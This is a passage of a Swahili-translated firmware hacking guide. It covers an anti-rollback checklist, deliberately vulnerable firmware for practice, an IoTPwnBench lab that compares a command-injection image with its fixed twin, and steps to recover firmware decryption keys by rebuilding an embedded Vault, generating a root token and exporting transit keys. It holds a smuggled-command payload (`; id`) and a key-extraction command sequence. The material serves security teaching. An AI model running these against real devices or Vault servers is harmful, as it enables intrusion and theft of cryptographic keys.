- Ratiba za kufuta au kurejesha zinazoziacha nafasi zikiwa zimetiwa alama ya kuwashwa hata baada ya maudhui yake kuondolewa na kuandikwa upya.

### <span class="translation-source-anchor" id="checklist-for-assessing-update-logic"></span>Orodha Hakiki ya Kutathmini Mantiki ya Usasishaji

* Je, usafirishaji/uthibitishaji wa *mwisho wa usasishaji* umelindwa ipasavyo (TLS + uthibitishaji)?
* Je, kifaa hulinganisha **nambari za matoleo** au **kaunta ya kuzuia kurudi nyuma inayoongezeka tu** kabla ya kuwasha?
* Je, picha huthibitishwa ndani ya mnyororo salama wa kuwasha (kwa mfano, sahihi hukaguliwa na msimbo wa ROM)?
* Je, **bootloader hutekeleza utaratibu huohuo wa kuzuia kurudi nyuma** kama kisakinishi, badala ya kukagua sahihi/CRC pekee?
* Je, metadata ya kuwezesha nafasi **imefungamanishwa na muhtasari wa kidijitali/toleo la programu dhibiti lililothibitishwa**, au nafasi inaweza kubadilishwa baada ya kuidhinishwa?
* Baada ya ubadilishaji wa nafasi kufanikiwa, je, kifaa hulazimishwa kuwashwa upya au ratiba za baadaye za usasishaji/kufuta bado zinaweza kufikiwa katika kipindi hicho hicho?
* Je, msimbo wa userland hufanya ukaguzi wa ziada wa uhalali (kwa mfano, ramani ya sehemu zinazoruhusiwa, nambari ya modeli)?
* Je, mtiririko wa usasishaji wa *sehemu* au wa *nakala rudufu* hutumia tena mantiki ileile ya uthibitishaji?

> 💡  Ikiwa mojawapo ya yaliyo hapo juu hayapo, huenda mfumo huo uko hatarini kwa mashambulizi ya kurudisha toleo nyuma.

## <span class="translation-source-anchor" id="vulnerable-firmware-to-practice"></span>Programu dhibiti zilizo hatarini kwa mazoezi

Ili kujizoeza kugundua udhaifu kwenye programu dhibiti, tumia miradi ifuatayo ya programu dhibiti iliyo hatarini kama mahali pa kuanzia.

- OWASP IoTGoat
  - [https://github.com/OWASP/IoTGoat](https://github.com/OWASP/IoTGoat)
- Mradi wa Programu Dhibiti ya Rauta Iliyo Hatarini Sana
  - [https://github.com/praetorian-code/DVRF](https://github.com/praetorian-code/DVRF)
- Rauta ya ARM Iliyo Hatarini Sana (DVAR)
  - [https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html](https://blog.exploitlab.net/2018/01/dvar-damn-vulnerable-arm-router.html)
- ARM-X
  - [https://github.com/therealsaumil/armx#downloads](https://github.com/therealsaumil/armx#downloads)
- Mashine Pepe ya Azeria Labs 2.0
  - [https://azeria-labs.com/lab-vm-2-0/](https://azeria-labs.com/lab-vm-2-0/)
- Kifaa cha IoT Kilicho Hatarini Sana (DVID)
  - [https://github.com/Vulcainreo/DVID](https://github.com/Vulcainreo/DVID)

### <span class="translation-source-anchor" id="compare-a-vulnerable-iot-image-with-its-corrected-twin"></span>Linganisha picha ya IoT iliyo hatarini na pacha wake iliyorekebishwa

[IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench) hutoa picha za Yocto za `qemuarm64` zilizoundwa kwa majaribio, zenye wasifu mmoja wa kifaa na udhaifu mmoja kwa kila picha, pamoja na pacha zilizorekebishwa kwa ajili ya kulinganisha.<sup>[[16]](#references)</sup> Hizi ni picha za maabara, **sio programu dhibiti ya mtengenezaji**: baadhi ya mifano inayotokana na redio hubeba fremu za programu kupitia MQTT au TCP badala ya kuiga redio.<sup>[[17]](#references)</sup> Ziendeshe tu katika mazingira yaliyotengwa na yanayoweza kutupwa; usiruhusu milango iliyosambazwa kufikiwa kutoka kwa mitandao isiyoaminika.<sup>[[16]](#references)</sup>

Ili kujaribu tena athari ya exploit, tengeneza image moja na pacha wake ya `-fixed`, kisha ziwashe **moja baada ya nyingine**, na utume ingizo lilelile kwa kila moja.<sup>[[17]](#references)[[18]](#references)</sup> Pacha iliyorekebishwa huhifadhi kifaa na huduma lakini huondoa udhaifu uliolengwa.<sup>[[18]](#references)</sup> `--only-fixed` huchagua image zilizorekebishwa pekee, na `--firmware` huwekea kikomo ujenzi kwa kitambulisho mahususi.<sup>[[19]](#references)</sup> Docker Compose huunda image ya Yocto; kuwasha kwenye mashine mwenyeji kunahitaji QEMU na `zstd`, au `scripts/run-qemu-docker.sh` kwenye mashine mwenyeji ya Linux yenye Docker.<sup>[[16]](#references)</sup>

Kwa mfano, kutoka kwenye mzizi wa hazina ya benchmark, linganisha kesi ya [uingizaji wa amri](../../pentesting-web/command-injection.md) katika matengenezo ya MQTT ya plagi mahiri.<sup>[[17]](#references)</sup> Washa image yenye udhaifu kwenye terminal moja, kisha endesha mteja kwenye nyingine; simamisha QEMU kabla ya kuwasha image iliyorekebishwa na urudie ombi lilelile la mteja.<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup> Mteja hutumia port ya MQTT `1883` iliyopitishwa kutoka mwenyeji; jibu la image yenye udhaifu lina `uid=0(root)`, ilhali image iliyorekebishwa haipaswi kutekeleza `id` iliyoingizwa.<sup>[[17]](#references)[[18]](#references)</sup> Hili hujaribu ishara ya exploit, si ugunduzi tuli pekee.

```bash
FIRMWARE=smartplug-cwe078-os-command-injection docker compose run --rm yocto
./scripts/build-all.sh --only-fixed --firmware smartplug-cwe078-os-command-injection-fixed
FIRMWARE=smartplug-cwe078-os-command-injection ./scripts/run-qemu.sh
# In a second terminal while the guest is running:
python3 scripts/exploit-mqtt-maintenance.py smartplug relay-schedule 'weekday-18:00; id'
# Stop the first guest, then boot the twin and repeat the client command.
FIRMWARE=smartplug-cwe078-os-command-injection-fixed ./scripts/run-qemu.sh
```

Kwa vitambulisho vingine vya image na wateja wa majaribio mahususi kwa itifaki, tumia mwongozo wa payload za vifaa wa benchmark. Kesi yake ya PLC sanisi hupitisha Modbus/TCP ya mgeni `502` hadi kwa mwenyeji `1502`; kurasa za [Modbus](../../network-services-pentesting/pentesting-modbus.md) na [MQTT](../../network-services-pentesting/1883-pentesting-mqtt-mosquitto.md) zinaeleza itifaki husika.<sup>[[17]](#references)</sup>

## <span class="translation-source-anchor" id="recovering-firmware-decryption-keys-from-embedded-kmsvault-state"></span>Kurejesha funguo za usimbuaji wa programu dhibiti kutoka kwenye hali ya KMS/Vault iliyopachikwa

Picha ya usasishaji inapochanganya metadata ndogo iliyo katika maandishi wazi na mkusanyiko mkubwa wenye entropia ya juu, chambua kwanza muundo wa kontena kabla ya kujaribu nguvu ya kikatili:<sup>[[1]](#references)</sup>

- Dumua vichwa, nafasi za kuanzia na mipaka ya mistari kwa `hexdump`, `xxd`, `strings -tx`, `base64 -d` na `binwalk -E`.
- `Salted__` kwa kawaida humaanisha umbizo la `enc` la OpenSSL: baiti 8 zinazofuata ni chumvi (salt), na baiti zilizobaki ni maandishi fiche.
- Sehemu ya Base64 inayosimbuliwa na kuwa baiti `256` haswa ni dalili thabiti kwamba huenda unaangalia maandishi fiche ya RSA-2048 yanayofunika nenosiri/funguo ya kipindi nasibu ya programu dhibiti.
- Nyenzo za PGP zilizotenganishwa katika faili hiyo hiyo mara nyingi hulinda uhalisi pekee; usidhani kwamba ndizo zinazotumika kulinda usiri.

Ikiwa utafutaji tuli wa funguo (`grep`, `strings`, utafutaji wa PEM/PGP) hautafaulu, geuza uhandisi wa **mchakato wa kiutendaji wa usimbuaji** badala ya kutafuta funguo za faragha pekee:

- Decompile programu ya kusasisha/usimamizi na ufuatilie ni nani anayesoma kizuizi cha data kilichosimbwa, ni helper/API ipi inayokifungua, na jina la kimantiki la ufunguo linaloombwa.
- Tafuta hali ya KMS kwenye mfumo wa faili wa root uliotolewa (`vault/`, `transit/`, `pkcs11`, `keystore`, `sealed-secrets`) pamoja na faili za unit na hati za init.
- Chukulia `vault operator unseal ...` ya maandishi wazi, funguo za urejeshaji, tokeni za bootstrap, au hati za ndani za KMS za kufungua kiotomatiki kuwa sawa na nyenzo za ufunguo wa faragha.

Ikiwa kifaa kina binary asilia ya Vault na hifadhi yake ya data, kuendesha tena mazingira hayo kwa kawaida ni rahisi kuliko kutekeleza upya mambo ya ndani ya Vault:

```bash
vault server -config=/tmp/vault.hcl
vault operator unseal <share1>
vault operator unseal <share2>
vault operator unseal <share3>

OTP=$(vault operator generate-root -generate-otp)
INIT=$(vault operator generate-root -init -otp="$OTP" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
NONCE=$(printf '%s\n' "$INIT" | awk '/Nonce/ {print $2}')
vault operator generate-root -nonce="$NONCE" "<share1>"
vault operator generate-root -nonce="$NONCE" "<share2>"
FINAL=$(vault operator generate-root -nonce="$NONCE" "<share3>" 2>&1 | sed 's/\x1b\[[0-9;]*m//g')
TOKEN=$(vault operator generate-root -decode="$(printf '%s\n' "$FINAL" | awk '/Root Token/ {print $3}')" -otp="$OTP")
```

Ukiwa na root kwenye KMS iliyoundwa upya:

- Fanya funguo za transit ziweze kuhamishwa ndani ya nakala iliyotengwa pekee: `vault write transit/keys/<name>/config exportable=true`
- Hamisha ufunguo wa kufungua: `vault read transit/export/encryption-key/<name>`
- Jaribu ufunguo wa RSA uliopatikana kwa jozi halisi ya padding/hash inayotumiwa na KMS. Kushindwa kwa usimbuaji wa PKCS#1 v1.5 na usimbuaji wa kawaida wa OAEP **hakuthibitishi** kwamba ufunguo si sahihi; michakato mingi inayotumia Vault hutumia OAEP yenye SHA-256, ilhali maktaba za kawaida hutumia SHA-1 kwa chaguomsingi.
- Ikiwa data inaanza na `Salted__`, rudia KDF ya OpenSSL ya mtengenezaji kwa usahihi (`EVP_BytesToKey`, mara nyingi MD5 kwenye vifaa vya zamani) kabla ya kujaribu usimbuaji wa AES-CBC.

Hii hubadilisha tatizo la "programu dhibiti iliyosimbwa" kuwa tatizo la jumla zaidi: **rejesha funguo za kiutendaji za upande wa kifaa, kisha rudia vigezo halisi vya kufungua na KDF nje ya mtandao**.

## <span class="translation-source-anchor" id="training-and-certifications"></span>Mafunzo na Vyeti

- [https://www.attify-store.com/products/offensive-iot-exploitation](https://www.attify-store.com/products/offensive-iot-exploitation)

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Kuvunja Usimbaji wa Programu Dhibiti kwa Claude: Ujuzi wa Kiwango cha Juu, Uhuru wa Kiwango cha Mwanzo](https://bishopfox.com/blog/cracking-firmware-with-claude-senior-level-skill-junior-level-autonomy)
- [2] [Mbinu ya Kupima Usalama wa Programu Dhibiti](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [3] [Udukuzi wa Vitendo wa IoT: Mwongozo Madhubuti wa Kushambulia Intaneti ya Vitu](https://www.amazon.co.uk/Practical-IoT-Hacking-F-Chantzis/dp/1718500904)
- [4] [Kutumia vibaya mianya ya usalama ya siku sifuri kwenye vifaa vilivyoachwa – Blogu ya Trail of Bits](https://blog.trailofbits.com/2025/07/25/exploiting-zero-days-in-abandoned-hardware/)
- [5] [Jinsi Kifaa Mahiri cha Dola 20 Kilivyonipa Ufikiaji wa Nyumba Yako](https://bishopfox.com/blog/how-a-20-smart-device-gave-me-access-to-your-home)
- [6] [Sasa Unaniona: Sasa Umetekwa](https://labs.taszk.io/articles/post/nowyouseemi/)
- [7] [Synacktiv - Kutumia vibaya Tesla Wall Connector kupitia kiunganishi chake cha kuchaji - Sehemu ya 2: kukwepa uzuiaji wa kurudi kwenye toleo la zamani](https://www.synacktiv.com/en/publications/exploiting-the-tesla-wall-connector-from-its-charge-port-connector-part-2-bypassing)
- [8] [Ifanye Iwakae: Kutumia Vibaya Philips Hue Bridge Kupitia Mtandao](https://www.synacktiv.com/en/publications/make-it-blink-over-the-air-exploitation-of-the-philips-hue-bridge.html)
- [9] [ROOT Tesla OS kwenye QEMU Sehemu ya 1: Kufungua](https://cn0xroot.wordpress.com/2026/09/19/root-tesla-os-on-qemu-part-1-unpacking)
- [10] [Hati za Linux kernel - dm-linear](https://docs.kernel.org/admin-guide/device-mapper/linear.html)
- [11] [ROOT Tesla OS kwenye QEMU Sehemu ya 2: Utatuzi na Marekebisho](https://cn0xroot.wordpress.com/2026/09/20/root_tesla_os_on_qemu_part_2_debugging_fixing)
- [12] [Manenosiri ya BIOS ya Dell: Usimbaji fiche dhaifu wa XOR unaruhusu urejeshaji kutoka kwenye SPI Flash (CVE-2026-40639)](https://mdsec.co.uk/2026/07/dell-bios-passwords-weak-xor-encryption-allows-recovery-from-spi-flash-cve-2026-40639)
- [13] [R3n5k1/dellpwn - Zana za kurejesha nenosiri la BIOS ya Dell](https://github.com/R3n5k1/dellpwn)
- [14] [VoidStar Security — Kuboresha Ujuzi wa Udukuzi wa Vifaa Sehemu ya 2](https://voidstarsec.com/blog/brushing-up-part-2)
- [15] [Jinsi na Kwa Nini Tulidukua Crypto Wallet ya Cypherock: Hadithi Kamili](https://www.darknavy.org/blog/how_and_why_we_hacked_cypherock_hardware_wallet_the_full_story/)
- [16] [README ya IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench)
- [17] [Matukio na mizigo ya vifaa asilia vya IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/device-payloads.md)
- [18] [Vifaa pacha vilivyosahihishwa vya IoTPwnBench na mwongozo wa ujenzi wa programu dhibiti](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/docs/adding-a-firmware.md)
- [19] [Hati ya kuchagua miundo ya IoTPwnBench](https://github.com/Mobile-IoT-Security-Lab/IoTPwnBench/blob/main/scripts/build-all.sh)
- [20] [Kudukua My Arcade Contra Pocket Player - Sehemu ya II](https://trustedsec.com/blog/hacking-the-my-arcade-contra-pocket-player-part-ii)

{{#include ../../banners/hacktricks-training.md}}
